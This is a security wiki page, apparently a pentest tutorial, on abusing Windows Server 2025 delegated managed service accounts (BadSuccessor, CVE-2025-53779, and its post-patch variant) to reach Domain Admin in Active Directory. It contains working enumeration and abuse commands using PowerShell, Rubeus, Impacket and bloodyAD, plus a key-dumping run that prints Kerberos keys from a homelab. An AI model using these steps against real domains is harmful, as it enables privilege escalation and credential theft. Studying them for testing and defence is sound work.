---
title: Delegated Managed Service Account
description: BadSuccessor, pre-patch and post-patch abuse
categories: [Active Directory, Privilege Escalation]
tags: [Active Directory, Privilege Escalation, Lateral Movement, ACL Abuse, Delegated Managed Service Account]
weight: 2
---

## Introduction
**Delegated Managed Service Account (dMSA)** is a new account type introduced in Windows Server 2025 that allows migration from a traditional service account to a machine account with managed and fully randomized keys, while disabling original service account passwords. Authentication for dMSA is linked to the device identity, which means that only specified machine identities mapped in Active Directory (AD) can access the account. dMSAs can be configured to have their passwords protected by Credential Guard where the service is running, mitigating against credential theft.

### Service Account Migration
A migration mechanism is also introduced with dMSA that allows the service of the replaced traditional service account to continue operation while the migration process is running. Several attributes on the newly created dMSA and the original service account help indicate the state of migration:
- On the new dMSA:
    - `msDS-ManagedAccountPrecededByLink`: Distinguished Name (DN) of the superseded traditional service account
    - `msDS-DelegatedMSAState`: a numerical value that indicates the state of migration. 1 means migration started, and 2 means migration completed
- On the original service account:
    - `msDS-SupersededManagedAccountLink`: Distinguished Name (DN) of the succeeding dMSA.
    - `msDS-SupersededServiceAccountState`: Same meaning as `msDS-DelegatedMSAState`, specifying original account migration state

**After migration, the KDC grants the dMSA all the permissions of the original (superseded) account.**

## BadSuccessor (CVE-2025-53779)
{{% alert title="Note" %}}
A patch for CVE-2025-53779 was included by Microsoft in patch `KB5063878`, released in August 12, 2025. Windows Server 2025 Domain controllers with build `26100.4946` are very likely to be patched. Please see the [post-patch section]({{< relref "/docs/active_directory/movement/acl_abuse/dmsa/#post-patch-badsuccessor">}}) for options to abuse the bug as an option for ACL abuse.
{{% /alert %}}
In may 2025, security researcher Yuval Gordon from Akamai discovered that the dMSA migration process can be abused elevate the privileges of **any account who can create all child objects inside any domain Organizational Unit (OU)**, even to the level of a Domain Admin. An attacker who controls such an account can achieve this by doing the following:
1. Create a dMSA inside the controlled OU instead of the `Managed Service Account` container.
2. "Simulate" the migration by setting the following attributes on the created dMSA:
    - `msDS-ManagedAccountPrecededByLink`: The DN of the target user or computer, even that of the Domain Admin.
    - `msDS-DelegatedMSAState`: 2, in order to simulate a completed migration.

For every Kerberos ticket issued for the dMSA from then on, the KDC would include the superseded account's SID and the SIDs of groups the superseded account is a member of inside the PAC. This effectively allows the attacker-controlled dMSA to "inherit" group memberships and permissions of the superseded account to domain services.

Furthermore, if the TGT request for the dMSA is successful, a new structure called `KERB-DMSA-KEY-PACKAGE` will be included in corresponding TGS-REP. It has two key-list fields: `current-keys` and `previous-keys`. The `current-keys` field stores Kerberos keys for the current account. The `previous-keys` will contain a Kerberos key of the superseded account.

### Enumeration
We can use [Get-BadSuccessorOUPermission.ps1](https://github.com/akamai/BadSuccessor/blob/main/Get-BadSuccessorOUPermissions.ps1) to enumerate users that has the sufficient permission to create all child objects on one or more OUs in the domain.
```shell-session
PS C:\Temp> .\Get-BadSuccessorOUPermissions.ps1

Identity         OUs
--------         ---
GUNDAM\amuro.ray {OU=badsuccessor,DC=GUNDAM,DC=local}
```
Alternatively, if we want to only know if our current use has the permissions, we can use the following PowerShell commands:
```PowerShell
Import-Module ActiveDirectory

$DC = (Get-ADDomainController -Discover -Writable).HostName

Get-ADOrganizationalUnit -Server $DC -Filter * `
    -Properties allowedChildClassesEffective -ErrorAction Stop |
    Where-Object { @($_.allowedChildClassesEffective).Count -gt 0 } |
    Select-Object DistinguishedName,
        @{Name='CanCreateDMSA'; Expression={
            $_.allowedChildClassesEffective -contains 'msDS-DelegatedManagedServiceAccount'
        }} |
    Format-List
```
Expected output example:
```txt
DistinguishedName : OU=badsuccessor,DC=GUNDAM,DC=local
CanCreateDMSA     : True
```
From a Linux attacker machine, we may use NetExec with the `badsuccessor` module.
```shell-session
╭─brian@rx-93-nu ~
╰─$ nxc ldap 10.10.0.3 -u amuro.ray -p Password1 -M badsuccessor
LDAP        10.10.0.3       389    RA-CAILUM        [*] Windows 11 / Server 2025 Build 26100 (name:RA-CAILUM) (domain:GUNDAM.local) (signing:Enforced) (channel binding:When Supported)
LDAP        10.10.0.3       389    RA-CAILUM        [+] GUNDAM.local\amuro.ray:Password1
BADSUCCE... 10.10.0.3       389    RA-CAILUM        [+] Found domain controller with operating system Windows Server 2025: 10.10.0.3 (RA-CAILUM.GUNDAM.local)
BADSUCCE... 10.10.0.3       389    RA-CAILUM        [+] Found 1 results
BADSUCCE... 10.10.0.3       389    RA-CAILUM        amuro.ray (S-1-5-21-790304770-1385196242-1780550448-1103), OU=badsuccessor,DC=GUNDAM,DC=local
```

### Abuse
We satisfy the prerequisites for abusing BadSuccessor if we have control over the user that permissions to create any child objects on one or more OUs on the domain.

We first create a dMSA object under the OU our user is allowed to create child objects under.
```PowerShell
New-ADServiceAccount -Name "attacker_dMSA" -DNSHostName "ra-cailum.gundam.local" `
-CreateDelegatedServiceAccount -PrincipalsAllowedToRetrieveManagedPassword "amuro.ray"`
-path "OU=badsuccessor,DC=GUNDAM,DC=local"
```
Next, we set the `msDS-ManagedAccountPrecededByLink` attribute to the DN of a privileged target account, such as the `bright.noa`, a member of the domain admins group.
```PowerShell
Set-ADServiceAccount attacker_dMSA -Add @{
    "msDS-ManagedAccountPrecededByLink" = "CN=Bright Noa,CN=Users,DC=GUNDAM,DC=local"
}
```
As well as setting `msDS-DelegatedMSAState` to 2, marking our simulated migration as completed.
```PowerShell
Set-ADServiceAccount attacker_dMSA -Replace @{"msDS-DelegatedMSAState" = 2}
```
> Note: If any of the two above commands fail, our user may not have the access rights to modify the attributes. But since our user is the owner of the dMSA account, we can give ourselves Full Control before modifying the attributes. See [this section]({{< relref "docs/active_directory/movement/acl_abuse/control_over_user/#modify-ownership">}}) for instructions on how to do so.

Now, we may use [Rubeus](https://github.com/GhostPack/Rubeus) to request a TGT for our user, then use it to request a TGT for the dMSA account we created in order to authenticate.
```cmd
.\Rubeus.exe asktgt /user:amuro.ray /password:Password1 /domain:gundam.local /enctype:AES256 /nowrap
.\Rubeus asktgs /targetuser:attacker_dmsa$ /service:krbtgt/gundam.local /enctype:aes256 `
/dmsa /opsec /nowrap /ptt /ticket:<user_tgt_base64>
```
> Note: Do not use the 1.6.4 stable release version of Rubeus, it does not contain the code that implement the `/dmsa` option. Compile the code in the master branch using Visual Studio manually.

We now may use pass-the-ticket to authenticate to the domain with the same permissions as `bright.noa`.

## Post-Patch Abuse (aka BetterSuccessor)
Microsoft published a patch for CVE-2025-53779 in August 2025. The patch was effective in closing the significant part of the risk associated with the vulnerability, but the technique remains relevant in certain scenarios. From Yuval Gordon's follow-up research, it is found that after patch, the KDC would reject the TGT request for the dMSA in the original abuse flow.

However, if the attacker has access rights to add the created dMSA's distinguished name into the `msDS-SupersededManagedAccountLink` attribute of the target account, the BadSuccessor technique may still be used post-patch as a mean to abuse excessive access rights over domain objects (`GenericAll`, `GenericWrite`, etc).

In the following demonstration, user `amuro.ray` now is granted full control to domain admin user, `bright.noa`.

![](/img/dmsa/bright_acl.png)

#### Windows Abuse
The same abuse process from pre-patch can be followed generally but with the exception that before a TGT was requested for the dMSA, we must set the `msDS-SupersededManagedAccountLink` and the `msDS-SupersededServiceAccountState` attributes of our target user to appropriate values. We may use PowerView function `Set-DomainObject` in order to do so.
```PowerShell
Set-DomainObject -Identity bright.noa -Set @{
    'msDS-SupersededManagedAccountLink' = 'CN=attacker_dMSA,OU=badsuccessor,DC=GUNDAM,DC=local'
}
Set-DomainObject -Identity bright.noa -Set @{ 'msDS-SupersededServiceAccountState' = 2 }
```
This would set up the link from the target account to the dMSA, which would satisfy the KDC's requirement for issuing us a TGT for the dMSA.

#### Linux Abuse
We use `badsuccessor.py` from Impacket to create a dMSA that has the `msDS-ManagedAccountPrecededByLink` set to the DN of the target account and its `msDS-DelegatedMSAState` set to 2.
```bash
badsuccessor.py -dmsa-name attacker_dMSA -action 'add' -target-account bright.noa \
-target-ou "OU=badsuccessor,DC=GUNDAM,DC=local" -principals-allowed amuro.ray \
gundam.local/amuro.ray:Password1
```

Next, we use `bloodyAD` to modify the `msDS-SupersededManagedAccountLink` of our target, `bright.noa`, to point to the dMSA we just created, and set its `msDS-SupersededServiceAccountState` to 2.
```bash
bloodyAD -H ra-cailum.gundam.local -d GUNDAM.local -u amuro.ray -p Password1\
  set object 'CN=BRIGHT NOA,CN=USERS,DC=GUNDAM,DC=LOCAL' \
  msDS-SupersededManagedAccountLink \
  -v 'CN=attacker_dMSA,OU=badsuccessor,DC=GUNDAM,DC=local'
```
```bash
bloodyAD -H ra-cailum.gundam.local -d GUNDAM.local -u amuro.ray -p Password1\
  set object 'CN=BRIGHT NOA,CN=USERS,DC=GUNDAM,DC=LOCAL' \
  msDS-SupersededServiceAccountState \
  -v 2
```

Lastly, we use `getST.py` from Impacket to request a TGT (which are just service tickets for `krbtgt/DOMAIN_FQDN`, btw) for our dMSA. This will give us a TGT inside a `.ccache` file we can use for pass-the-ticket authentication.
```bash
getST.py -dc-ip 10.10.0.3 -dmsa -self -impersonate 'attacker_dMSA$' gundam.local/amuro.ray:Password1
```

To dump keys stored in the `KERB-DMSA-KEY-PACKAGE` structure inside the TGS-REP, we can use a modified version of Impacket getST.py ([link](https://gist.github.com/RandomChugokujin/cfabe92d89b3667f4fccfea7057335bb)) with the `-dump-dmsa-keys` option. Those in the `Current keys` section are Kerberos keys for the dMSA account, while the key inside `Previous keys` are for the target account we simulated migration for.
> Note: If the algoritm for the key of our target account is RC4-HMAC (Etype 23), its value can be used as the NT hash for pass-the-hash authentication.
```shell-session
╭─brian@rx-93-nu homelab/gundam.local/dmsa-investigation
╰─$ python getST-dmsa-dump.py -dc-ip 10.10.0.3 -dmsa -dump-dmsa-keys -self \
-impersonate 'attacker_dMSA$' gundam.local/amuro.ray:Password1
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating attacker_dMSA$
[*] Requesting S4U2self
[!] Printing dMSA long-term keys; terminal output and captured logs contain credentials
[*] DMSA reply diagnostic
  Status          : package-present
  Reply encryption: AES256-CTS-HMAC-SHA1-96 (etype 18)
  Key usage       : 8
  Decrypted reply : 437 bytes
  PA-DATA         : 171 (KERB-DMSA-KEY-PACKAGE), 165 (PA-SUPPORTED-ENCTYPES)

  Package 1: KERB-DMSA-KEY-PACKAGE

    Current keys (3)
      Etype  Algorithm                      Bytes
      -----  -----------------------------  -----
         18  AES256-CTS-HMAC-SHA1-96           32
        Key (hex): 1ab7c50fe0f706e9ecbc26ccc24c17de6a0ab47e3a742841e9d7c20fef5282e1
         17  AES128-CTS-HMAC-SHA1-96           16
        Key (hex): bbcaca7acbf971018d62eb6c9a0cf532
         23  RC4-HMAC                          16
        Key (hex): f1aaa871220d46d30fe77fc87aeb5d8d

    Previous keys (1)
      Etype  Algorithm                      Bytes
      -----  -----------------------------  -----
         23  RC4-HMAC                          16
        Key (hex): 64f12cddaa88057e06a81b54e73b949b

    Interval [2] (raw): 16010130172438Z
    Interval [4] (raw): 16010130172938Z
    Interval values are not ticket validity timestamps.
    Reserved bytes    : 0
[*] Saving ticket in attacker_dMSA$@krbtgt_GUNDAM.LOCAL@GUNDAM.LOCAL.ccache
```

## References
1. [Microsoft Learn - Delegated Managed Service Accounts overview](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/delegated-managed-service-accounts/delegated-managed-service-accounts-overview)
2. [Akamai - BadSuccessor: Abusing dMSA to Escalate Privileges in Active Directory](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory?)
3. [Akamai - BadSuccessor Is Dead, Long Live BadSuccessor(?)](https://www.akamai.com/blog/security-research/badsuccessor-is-dead-analyzing-badsuccessor-patch?)
4. [Altered Security - BetterSuccessor: Still abusing dMSA for Privilege Escalation](https://www.alteredsecurity.com/post/bettersuccessor-still-abusing-dmsa-for-privilege-escalation-badsuccessor-after-patch)

## AI Usage Declaration
LLM (GPT-6.1-sol) was used to assist with research for the creation of this article and was used to modify Impacket `getST.py` into `getST-dmsa-dump.py`. The script was tested against a Windows Server 2025 domain controller.
